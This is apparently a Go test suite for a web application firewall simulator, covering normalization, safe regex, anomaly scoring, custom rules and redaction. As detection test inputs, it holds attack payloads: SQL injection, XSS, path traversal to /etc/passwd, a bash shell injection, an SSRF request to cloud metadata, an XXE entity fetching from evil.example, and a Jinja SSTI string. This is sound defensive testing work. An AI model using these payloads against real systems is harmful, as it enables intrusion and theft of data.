package waf

import (
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

func boolPtr(v bool) *bool { return &v }

func TestSimulatorNormalizationMatchesRustSemantics(t *testing.T) {
	t.Parallel()

	t.Run("double URL decode and plus space in query", func(t *testing.T) {
		res := normalizeBytes([]byte("q=UNION+%2553%2545%254c%2545%2543%2554+1"), queryScratchBytes, normOptQuery)
		if string(res.bytes) != "q=union select 1" || res.urlDecodePasses != 2 || res.truncated {
			t.Fatalf("got %q passes=%d trunc=%v", res.bytes, res.urlDecodePasses, res.truncated)
		}
	})

	t.Run("malformed percent encoding preserved safely", func(t *testing.T) {
		res := normalizeBytes([]byte("a=%ZZ%2&b=%"), queryScratchBytes, normOptQuery)
		if string(res.bytes) != "a=%zz%2&b=%" {
			t.Fatalf("got %q", res.bytes)
		}
	})

	t.Run("HTML named decimal and hex entities", func(t *testing.T) {
		res := normalizeBytes([]byte(`&lt;script&gt;&#60;img&#x20;onerror=&#34;alert(1)&#x22;&gt;&amp;&apos;`), queryScratchBytes, normOptQuery)
		want := `<script><img onerror="alert(1)">&'`
		if string(res.bytes) != want {
			t.Fatalf("got %q want %q", res.bytes, want)
		}
	})

	t.Run("SQL inline and MySQL conditional comments", func(t *testing.T) {
		res := normalizeBytes([]byte("1+UNION/**/SELECT+/*!50000password*/+FROM/*x*/users"), queryScratchBytes, normOptQuery)
		if string(res.bytes) != "1 union select password from users" {
			t.Fatalf("got %q", res.bytes)
		}
		res2 := normalizeBytes([]byte("/*!50000UNION*/ /*!50000SELECT*/ 1"), queryScratchBytes, normOptQuery)
		if string(res2.bytes) != " union select 1" {
			t.Fatalf("got %q", res2.bytes)
		}
	})

	t.Run("null bytes stripped from raw percent and entity", func(t *testing.T) {
		res := normalizeBytes([]byte("a\x00b%00c&#0;d"), queryScratchBytes, normOptQuery)
		if string(res.bytes) != "abcd" || !res.hadNullByte {
			t.Fatalf("got %q hadNull=%v", res.bytes, res.hadNullByte)
		}
	})

	t.Run("path canonicalization over 128 segments", func(t *testing.T) {
		var sb strings.Builder
		for i := 0; i < 128; i++ {
			sb.WriteString("/a")
		}
		expected := sb.String() + "/.git/config"
		sb.WriteString("/.git/x/../config")
		res := normalizeBytes([]byte(sb.String()), pathScratchBytes, normOptPathCanonical)
		if string(res.bytes) != expected || !res.hadTraversal {
			t.Fatalf("got %q hadTraversal=%v", res.bytes, res.hadTraversal)
		}
	})

	t.Run("unclosed SQL comments remain linear time", func(t *testing.T) {
		input := []byte(strings.Repeat("/*a", 21845))
		start := time.Now()
		res := normalizeBytes(input, bodyScratchBytes, normOptBody)
		if len(res.bytes) != len(input) {
			t.Fatalf("len=%d want %d", len(res.bytes), len(input))
		}
		if elapsed := time.Since(start); elapsed > 500*time.Millisecond {
			t.Fatalf("unclosed SQL comments took too long: %v", elapsed)
		}
	})
}

func TestSafeRegexValidationAndLinearExecution(t *testing.T) {
	t.Parallel()

	re, err := compileSafeRegex([]byte(`(?i)^/api/v[0-9]+/(?:users|items)/\d{2,4}$`))
	if err != nil {
		t.Fatal(err)
	}
	for _, match := range []string{"/API/v2/Users/123", "/api/v10/items/9999"} {
		if _, _, ok := re.findFirst([]byte(match)); !ok {
			t.Fatalf("expected match for %q", match)
		}
	}
	for _, noMatch := range []string{"/api/v2/users/1", "/api/v2/users/12345", "/x/api/v2/users/123"} {
		if _, _, ok := re.findFirst([]byte(noMatch)); ok {
			t.Fatalf("unexpected match for %q", noMatch)
		}
	}

	// ReDoS linear-time immunity.
	evilRe, err := compileSafeRegex([]byte(`(a+)+$`))
	if err != nil {
		t.Fatal(err)
	}
	evil := make([]byte, 4097)
	for i := 0; i < 4096; i++ {
		evil[i] = 'a'
	}
	evil[4096] = 'b'
	start := time.Now()
	if _, _, ok := evilRe.findFirst(evil); ok {
		t.Fatal("evil input must not match")
	}
	if _, _, ok := evilRe.findFirst(evil[:4096]); !ok {
		t.Fatal("all-a input must match")
	}
	if time.Since(start) > 500*time.Millisecond {
		t.Fatalf("ReDoS regex took too long: %v", time.Since(start))
	}

	// Rejected nonlinear & malformed patterns.
	for _, bad := range []string{
		"",
		`(a)\1`,
		`foo(?=bar)`,
		`foo(?!bar)`,
		`(?<=foo)bar`,
		`(?<!foo)bar`,
		`(abc`,
		`abc)`,
		`[abc`,
		`a{65}`,
		`a{5,3}`,
		`a**`,
		`(a{20}){20}`,
		strings.Repeat("a", 513),
	} {
		if err := ValidateSafeRegex(bad); err == nil {
			t.Fatalf("expected error for invalid regex %q", bad)
		}
	}
}

func TestSimulatorAllTenManagedCategoriesIncludingBody(t *testing.T) {
	t.Parallel()
	cfg := Configuration{DefaultMode: ModeDeny, Profile: ProfileBalanced}

	cases := []struct {
		name    string
		req     SimulateRequest
		wantCat string
		wantAct string
		wantTgt string
	}{
		{
			name:    "lfi path traversal",
			req:     SimulateRequest{Method: "GET", Path: "/files/../../etc/passwd"},
			wantCat: "lfi", wantAct: ModeDeny, wantTgt: "path",
		},
		{
			name:    "sqli double-encoded comment in body",
			req:     SimulateRequest{Method: "POST", Path: "/api/search", Body: `{"q":"1 UNION/**/SELECT/*!50000 password*/ FROM users"}`},
			wantCat: "sqli", wantAct: ModeDeny, wantTgt: "body",
		},
		{
			name:    "xss html-entity in body",
			req:     SimulateRequest{Method: "POST", Path: "/api/comment", Body: `text=&lt;script&gt;alert(1)&lt;/script&gt;`},
			wantCat: "xss", wantAct: ModeDeny, wantTgt: "body",
		},
		{
			name:    "rce shell injection in body",
			req:     SimulateRequest{Method: "POST", Path: "/api/run", Body: `cmd=/bin/bash -c id`},
			wantCat: "rce", wantAct: ModeDeny, wantTgt: "body",
		},
		{
			name:    "ssrf cloud metadata in body",
			req:     SimulateRequest{Method: "POST", Path: "/api/fetch", Body: `url=http://169.254.169.254/latest/meta-data/`},
			wantCat: "ssrf", wantAct: ModeDeny, wantTgt: "body",
		},
		{
			name:    "xxe entity in body",
			req:     SimulateRequest{Method: "POST", Path: "/api/xml", Body: `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://evil.example/dtd">]>`},
			wantCat: "xxe", wantAct: ModeDeny, wantTgt: "body",
		},
		{
			name:    "ssti jinja in body",
			req:     SimulateRequest{Method: "POST", Path: "/api/tpl", Body: `name={{''.__class__.__mro__[1].__subclasses__()}}`},
			wantCat: "ssti", wantAct: ModeDeny, wantTgt: "body",
		},
		{
			name:    "sensitive_file git config canonicalized",
			req:     SimulateRequest{Method: "GET", Path: "/foo/../.git/config"},
			wantCat: "sensitive_file", wantAct: ModeDeny, wantTgt: "path",
		},
		{
			name:    "scanner_ua sqlmap",
			req:     SimulateRequest{Method: "GET", Path: "/", Headers: "User-Agent: sqlmap/1.7"},
			wantCat: "scanner_ua", wantAct: ModeDeny, wantTgt: "headers",
		},
		{
			name:    "protocol_anomaly trace method",
			req:     SimulateRequest{Method: "TRACE", Path: "/"},
			wantCat: "protocol_anomaly", wantAct: ModeDeny, wantTgt: "method",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			res := SimulateEvaluation(cfg, tc.req)
			if res.Action != tc.wantAct {
				t.Fatalf("action=%q want %q (score=%d/%d rules=%v)", res.Action, tc.wantAct, res.Score, res.AnomalyThreshold, res.RuleIDs)
			}
			if res.Category != tc.wantCat {
				t.Fatalf("category=%q want %q (rule=%q)", res.Category, tc.wantCat, res.RuleID)
			}
			if res.Target != tc.wantTgt {
				t.Fatalf("target=%q want %q", res.Target, tc.wantTgt)
			}
		})
	}
}

func TestSimulatorProfilesAnomalyScoringAndOverrides(t *testing.T) {
	t.Parallel()

	// Single low-score (3) heuristic under balanced (threshold 5) allows,
	// under strict (threshold 3) denies!
	lowScoreReq := SimulateRequest{
		Method: "GET",
		Path:   "/actuator/env",
	}
	balanced := SimulateEvaluation(Configuration{DefaultMode: ModeDeny, Profile: ProfileBalanced}, lowScoreReq)
	if balanced.Action != "allow" || balanced.Score != 3 || balanced.AnomalyThreshold != 5 || balanced.Threshold != 5 {
		t.Fatalf("balanced single low-score = %+v", balanced)
	}
	strict := SimulateEvaluation(Configuration{DefaultMode: ModeDeny, Profile: ProfileStrict}, lowScoreReq)
	if strict.Action != ModeDeny || strict.Score != 3 || strict.AnomalyThreshold != 3 || strict.Threshold != 3 {
		t.Fatalf("strict single low-score = %+v", strict)
	}

	// Accumulate two score-3 hits under balanced (3 + 3 = 6 >= 5) -> deny!
	comboReq := SimulateRequest{
		Method:  "GET",
		Path:    "/actuator/env",
		Headers: "X-Original-URL: /admin",
	}
	combo := SimulateEvaluation(Configuration{DefaultMode: ModeDeny, Profile: ProfileBalanced}, comboReq)
	if combo.Action != ModeDeny || combo.Score < 6 || len(combo.RuleIDs) < 2 {
		t.Fatalf("combined anomaly score = %+v", combo)
	}

	// Group override `off` disables category; rule override `observe` downgrades deny to observe.
	groupOff := SimulateEvaluation(Configuration{
		DefaultMode:        ModeDeny,
		Profile:            ProfileBalanced,
		RuleGroupOverrides: map[string]GroupOverride{"sqli": {Mode: "off"}},
	}, SimulateRequest{Method: "GET", Path: "/", Query: "q=1+union+select+1"})
	if groupOff.Action != "allow" {
		t.Fatalf("group off should allow: %+v", groupOff)
	}

	ruleObs := SimulateEvaluation(Configuration{
		DefaultMode:   ModeDeny,
		Profile:       ProfileBalanced,
		RuleOverrides: map[string]RuleOverride{"managed-git-config": {Mode: "observe"}},
	}, SimulateRequest{Method: "GET", Path: "/.git/config"})
	if ruleObs.Action != ModeObserve || ruleObs.RuleID != "managed-git-config" {
		t.Fatalf("rule observe override = %+v", ruleObs)
	}
}

func TestSimulatorCustomRulesMultiConditionAndExclusions(t *testing.T) {
	t.Parallel()

	cfg := Configuration{
		DefaultMode: ModeDeny,
		Profile:     ProfileBalanced,
		CustomRules: []CustomRule{
			{
				ID:       "allow-health-ip",
				Priority: -10,
				Action:   "allow_skip",
				Logic:    "all",
				Conditions: []RuleCondition{
					{Field: "ip", Operator: "cidr", Value: "10.0.0.0/8"},
					{Field: "path", Operator: "prefix", Value: "/internal/"},
				},
			},
			{
				ID:       "block-api-regex",
				Priority: 10,
				Action:   "deny",
				Logic:    "all",
				Conditions: []RuleCondition{
					{Field: "method", Operator: "equals", Value: "POST"},
					{Field: "path", Operator: "prefix", Value: "/api/"},
					{Field: "header", HeaderName: "x-tenant", Operator: "regex", Value: `^evil-[0-9]+$`},
				},
			},
		},
		Exclusions: []Exclusion{
			{ID: "excl-xss-articles", RuleGroup: "xss", PathPrefix: "/api/articles", Method: "POST"},
			{ID: "excl-git-public", RuleID: "managed-git-config", PathPrefix: "/public/"},
		},
	}

	// allow_skip short-circuits even when payload contains SQLi.
	skipped := SimulateEvaluation(cfg, SimulateRequest{
		Method:   "GET",
		Path:     "/internal/diag",
		Query:    "q=union+select+1",
		SourceIP: "10.1.2.3",
	})
	if skipped.Action != "allow" || len(skipped.ExcludedBy) == 0 {
		t.Fatalf("allow_skip failed: %+v", skipped)
	}

	// Multi-condition custom rule matches when all 3 match.
	hit := SimulateEvaluation(cfg, SimulateRequest{
		Method:  "POST",
		Path:    "/api/submit",
		Headers: "X-Tenant: evil-42",
	})
	if hit.Action != ModeDeny || hit.RuleID != "block-api-regex" {
		t.Fatalf("custom rule hit = %+v", hit)
	}

	// Newline injection in unrelated header must NOT spoof X-Tenant!
	spoof := SimulateEvaluation(cfg, SimulateRequest{
		Method:  "POST",
		Path:    "/api/submit",
		Headers: "X-Other: safe%0aX-Tenant: evil-42",
	})
	if spoof.Action != "allow" {
		t.Fatalf("header newline spoofing should not trigger X-Tenant: %+v", spoof)
	}

	// XSS group excluded on POST /api/articles, while SQLi on same path still denied!
	xssAllowed := SimulateEvaluation(cfg, SimulateRequest{
		Method: "POST",
		Path:   "/api/articles/new",
		Body:   "<script>alert(1)</script>",
	})
	if xssAllowed.Action != "allow" || len(xssAllowed.ExcludedBy) == 0 {
		t.Fatalf("xss exclusion failed: %+v", xssAllowed)
	}
	sqliDenied := SimulateEvaluation(cfg, SimulateRequest{
		Method: "POST",
		Path:   "/api/articles/new",
		Body:   "union select password from users",
	})
	if sqliDenied.Action != ModeDeny || sqliDenied.Category != "sqli" {
		t.Fatalf("sqli on excluded xss path must still deny: %+v", sqliDenied)
	}

	// Canonical-path exclusion: `/public/../.git/config` canonicalizes to `/.git/config` so exclusion does NOT bypass!
	bypassAttempt := SimulateEvaluation(cfg, SimulateRequest{
		Method: "GET",
		Path:   "/public/../.git/config",
	})
	if bypassAttempt.Action != ModeDeny {
		t.Fatalf("traversal must not bypass canonical path exclusion: %+v", bypassAttempt)
	}

	// Truncated canonical path (>4096B) fails closed on exclusions.
	longPath := "/public/" + strings.Repeat("a", 4100) + "/.git/config"
	truncExcl := SimulateEvaluation(cfg, SimulateRequest{
		Method: "GET",
		Path:   longPath,
	})
	if len(truncExcl.ExcludedBy) != 0 {
		t.Fatalf("truncated path must not match path exclusion: %+v", truncExcl.ExcludedBy)
	}
}

func TestSimulatorTruncatedBodyActionsOverlayAndRedaction(t *testing.T) {
	t.Parallel()

	// 1. Truncated body 3 actions on clean prefix.
	for _, tc := range []struct {
		truncAct string
		wantAct  string
		wantRsn  string
	}{
		{TruncatedBodyAllowSilent, "allow", "clean"},
		{TruncatedBodyObserveSkip, ModeObserve, "body_window_skipped"},
		{TruncatedBodyDeny, ModeDeny, "body_truncated_denied"},
	} {
		cfg := Configuration{DefaultMode: ModeDeny, BodyTruncatedAction: tc.truncAct}
		res := SimulateEvaluation(cfg, SimulateRequest{
			Method:        "POST",
			Path:          "/upload",
			Body:          "clean prefix bytes",
			BodyTruncated: true,
		})
		if res.Action != tc.wantAct || res.Reason != tc.wantRsn {
			t.Fatalf("trunc=%s got action=%q reason=%q, want %q/%q", tc.truncAct, res.Action, res.Reason, tc.wantAct, tc.wantRsn)
		}
	}

	// 2. Malicious prefix still denied even under allow_silent.
	maliciousTrunc := SimulateEvaluation(Configuration{
		DefaultMode:         ModeDeny,
		BodyTruncatedAction: TruncatedBodyAllowSilent,
	}, SimulateRequest{
		Method:        "POST",
		Path:          "/upload",
		Body:          "<script>alert(1)</script>",
		BodyTruncated: true,
	})
	if maliciousTrunc.Action != ModeDeny {
		t.Fatalf("malicious prefix on allow_silent must still deny: %+v", maliciousTrunc)
	}

	// 3. Structured overlay override (mode + profile + block_response).
	ovRes := SimulateEvaluation(Configuration{DefaultMode: ModeObserve, Profile: ProfileRelaxed}, SimulateRequest{
		Method: "GET",
		Path:   "/actuator/env",
		OverlayOverride: &EntryOverlay{
			Mode:          ModeDeny,
			Profile:       ProfileStrict,
			BlockResponse: &BlockResponseConfig{StatusCode: 451, Message: "Entry blocked"},
		},
	})
	if ovRes.Action != ModeDeny || ovRes.StatusCode != 451 || ovRes.BlockMessage != "Entry blocked" || ovRes.EffectiveProfile != ProfileStrict {
		t.Fatalf("overlay override = %+v", ovRes)
	}

	// 4. Secret redaction in matched_sample.
	headerSecret := SimulateEvaluation(Configuration{DefaultMode: ModeDeny}, SimulateRequest{
		Method:  "GET",
		Path:    "/",
		Headers: "Authorization: Bearer super-secret-jwt-token sqlmap",
	})
	if strings.Contains(headerSecret.MatchedSample, "super-secret-jwt-token") || !strings.Contains(headerSecret.MatchedSample, "[REDACTED]") {
		t.Fatalf("Authorization secret leaked in matched_sample: %q", headerSecret.MatchedSample)
	}

	querySecret := SimulateEvaluation(Configuration{DefaultMode: ModeDeny}, SimulateRequest{
		Method: "GET",
		Path:   "/login",
		Query:  "password=MySecretPass123&q=1+union+select+1",
	})
	if strings.Contains(querySecret.MatchedSample, "MySecretPass123") {
		t.Fatalf("password leaked in matched_sample: %q", querySecret.MatchedSample)
	}
}

func TestSimulateEndpointHasZeroSideEffects(t *testing.T) {
	t.Parallel()
	catalog := newMemoryCatalog()
	store := newMemoryConfigStore()
	controller := newUIController(t, uiControllerOptions{
		catalog:  catalog,
		overlays: catalog,
		events:   catalog,
		configs:  store,
		config:   `{"default_mode":"deny","profile":"balanced"}`,
	})
	beforeCfg := controller.currentConfig()

	rec := httptest.NewRecorder()
	controller.ServeHTTP(rec, uiJSONRequest(http.MethodPost, "/api/simulate", `{
		"method": "POST",
		"path": "/api/login",
		"headers": {"User-Agent": "sqlmap/1.8", "Authorization": "Bearer secret-tok-999"},
		"body": "q=1 UNION/**/SELECT 1"
	}`))
	if rec.Code != http.StatusOK {
		t.Fatalf("status=%d body=%s", rec.Code, rec.Body.String())
	}
	body := rec.Body.String()
	if !strings.Contains(body, `"action":"deny"`) || !strings.Contains(body, `"threshold":5`) || !strings.Contains(body, `"excluded_rules":[]`) || strings.Contains(body, "secret-tok-999") {
		t.Fatalf("unexpected simulate response: %s", body)
	}
	if len(catalog.events) != 0 || store.snapshot().DefaultMode != "" || controller.currentConfig().DefaultMode != beforeCfg.DefaultMode {
		t.Fatalf("simulate must have zero side effects: events=%d store=%+v", len(catalog.events), store.snapshot())
	}
}

func TestSimulatorBodyCapAutoTruncationAndParityEdgeCases(t *testing.T) {
	t.Parallel()

	// 1. Body exceeding body_inspect_max_bytes triggers body_truncated_action even when BodyTruncated == false.
	res := SimulateEvaluation(Configuration{
		DefaultMode:         ModeDeny,
		BodyInspectMaxBytes: 4096,
		BodyTruncatedAction: TruncatedBodyDeny,
	}, SimulateRequest{
		Method:        "POST",
		Path:          "/upload",
		Body:          strings.Repeat("a", 8192),
		BodyTruncated: false,
	})
	if res.Action != ModeDeny || res.RuleID != "waf-body-truncated" || res.Reason != "body_truncated_denied" {
		t.Fatalf("body exceeding body_inspect_max_bytes must trigger truncated action: %+v", res)
	}

	// 2. simRequiresBody filters custom body rules by exact-method AND predicate.
	allGroupsOff := map[string]GroupOverride{}
	for _, cat := range canonicalCategoriesList {
		allGroupsOff[cat] = GroupOverride{Mode: "off"}
	}
	methodBodyCfg := Configuration{
		DefaultMode:         ModeDeny,
		RuleGroupOverrides:  allGroupsOff,
		BodyTruncatedAction: TruncatedBodyDeny,
		CustomRules: []CustomRule{{
			ID:     "post-only-body",
			Logic:  "all",
			Action: "deny",
			Conditions: []RuleCondition{
				{Field: "method", Operator: "equals", Value: "POST"},
				{Field: "body", Operator: "contains", Value: "secret"},
			},
		}},
	}
	getTrunc := SimulateEvaluation(methodBodyCfg, SimulateRequest{
		Method:        "GET",
		Path:          "/items",
		Body:          "clean",
		BodyTruncated: true,
	})
	if getTrunc.Action != "allow" || getTrunc.Reason != "clean" {
		t.Fatalf("GET must not require body when only POST custom body rule is active: %+v", getTrunc)
	}
	postTrunc := SimulateEvaluation(methodBodyCfg, SimulateRequest{
		Method:        "POST",
		Path:          "/items",
		Body:          "clean",
		BodyTruncated: true,
	})
	if postTrunc.Action != ModeDeny || postTrunc.RuleID != "waf-body-truncated" {
		t.Fatalf("POST must require body when POST custom body rule is active: %+v", postTrunc)
	}

	// 3. parseNumericOrLen rejects leading '+' (falls back to byte length 4, matching Rust parse_i64_ascii).
	plusCfg := Configuration{
		DefaultMode: ModeDeny,
		CustomRules: []CustomRule{{
			ID:     "gt-ten",
			Action: "deny",
			Conditions: []RuleCondition{
				{Field: "header", HeaderName: "x-num", Operator: "gt", Value: "10"},
			},
		}},
	}
	plusRes := SimulateEvaluation(plusCfg, SimulateRequest{
		Method:  "GET",
		Path:    "/",
		Headers: "X-Num: +123",
	})
	if plusRes.Action != "allow" {
		t.Fatalf("+123 must fall back to length 4 (<= 10) matching Rust parse_i64_ascii: %+v", plusRes)
	}
	plainRes := SimulateEvaluation(plusCfg, SimulateRequest{
		Method:  "GET",
		Path:    "/",
		Headers: "X-Num: 123",
	})
	if plainRes.Action != ModeDeny || plainRes.RuleID != "gt-ten" {
		t.Fatalf("123 must parse as 123 (> 10): %+v", plainRes)
	}

	// 4. Scoped allow_skip records one group-level excluded_by/excluded_rules entry instead of dumping all group rules.
	skipCfg := Configuration{
		DefaultMode: ModeDeny,
		CustomRules: []CustomRule{{
			ID:         "skip-xss-blog",
			Action:     "allow_skip",
			SkipGroups: []string{"xss"},
			Conditions: []RuleCondition{
				{Field: "path", Operator: "prefix", Value: "/blog/"},
			},
		}},
	}
	cleanSkip := SimulateEvaluation(skipCfg, SimulateRequest{
		Method: "GET",
		Path:   "/blog/hello",
	})
	if cleanSkip.Action != "allow" || len(cleanSkip.ExcludedBy) != 1 || len(cleanSkip.ExcludedRules) != 1 || cleanSkip.ExcludedBy[0].RuleGroup != "xss" || cleanSkip.ExcludedBy[0].ExclusionID != "skip-xss-blog" {
		t.Fatalf("expected single concise group allow_skip excluded_by entry, got %+v", cleanSkip.ExcludedBy)
	}
}

func TestSimulatorMatchesParityCorpusCanonicalFixtures(t *testing.T) {
	t.Parallel()
	raw, err := os.ReadFile(filepath.Join("..", "..", "testing", "corpus", "waf", "parity-cases.json"))
	if err != nil {
		t.Fatalf("read parity corpus: %v", err)
	}
	var corpus struct {
		Cases []struct {
			ID               string          `json:"id"`
			Config           json.RawMessage `json:"config"`
			Overlay          json.RawMessage `json:"overlay,omitempty"`
			Method           string          `json:"method,omitempty"`
			Path             string          `json:"path"`
			Query            string          `json:"query,omitempty"`
			Headers          string          `json:"headers,omitempty"`
			Body             string          `json:"body,omitempty"`
			BodyTruncated    bool            `json:"body_truncated,omitempty"`
			Source           string          `json:"source,omitempty"`
			EntryID          string          `json:"entry_id,omitempty"`
			ExpectedAction   string          `json:"expected_action"`
			ExpectedCategory string          `json:"expected_category,omitempty"`
			ForbidLeaks      []string        `json:"forbid_leaks,omitempty"`
		} `json:"cases"`
	}
	if err := json.Unmarshal(raw, &corpus); err != nil {
		t.Fatalf("unmarshal parity corpus: %v", err)
	}
	if len(corpus.Cases) < 100 {
		t.Fatalf("corpus cases = %d, want >= 100", len(corpus.Cases))
	}
	for _, tc := range corpus.Cases {
		cfg, err := ParseConfiguration(tc.Config)
		if err != nil {
			t.Fatalf("%s: ParseConfiguration(%s): %v", tc.ID, tc.Config, err)
		}
		var overlay *EntryOverlay
		if len(tc.Overlay) > 0 {
			overlay, err = ParseEntryOverlay(tc.Overlay)
			if err != nil {
				t.Fatalf("%s: ParseEntryOverlay(%s): %v", tc.ID, tc.Overlay, err)
			}
		}
		method := tc.Method
		if method == "" {
			method = "GET"
		}
		headers := tc.Headers
		if headers == "" {
			headers = "content-type: application/octet-stream"
		}
		source := tc.Source
		if source == "" {
			source = "192.0.2.10"
		}
		res := SimulateEvaluation(cfg, SimulateRequest{
			Method:          method,
			Path:            tc.Path,
			Query:           tc.Query,
			Headers:         SimulateHeaders(headers),
			Body:            tc.Body,
			BodyTruncated:   tc.BodyTruncated,
			SourceIP:        source,
			EntryID:         tc.EntryID,
			OverlayOverride: overlay,
		})
		if tc.ExpectedAction != "" && res.Action != tc.ExpectedAction {
			t.Fatalf("%s: action=%q want %q (rule=%q cat=%q reason=%q)", tc.ID, res.Action, tc.ExpectedAction, res.RuleID, res.Category, res.Reason)
		}
		if tc.ExpectedCategory != "" && res.Category != tc.ExpectedCategory {
			t.Fatalf("%s: category=%q want %q (rule=%q)", tc.ID, res.Category, tc.ExpectedCategory, res.RuleID)
		}
		for _, secret := range tc.ForbidLeaks {
			low := strings.ToLower(secret)
			if strings.Contains(strings.ToLower(res.MatchedSample), low) {
				t.Fatalf("%s: matched_sample leaked %q", tc.ID, secret)
			}
		}
	}
}
